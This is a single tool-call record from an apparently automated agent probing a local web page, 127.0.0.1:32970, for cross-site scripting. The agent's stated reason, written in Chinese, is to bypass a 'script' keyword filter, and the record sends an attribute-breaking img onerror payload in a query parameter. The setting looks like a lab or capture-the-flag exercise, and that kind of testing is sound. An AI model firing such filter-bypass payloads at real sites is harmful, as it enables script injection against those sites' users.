# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 img onerror 绕过 script 关键字过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"identifier":"probe_img_payload","keyword":"onerror","query":{"name":"\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:32970/page"},"identifier":"probe_img_payload"}
```

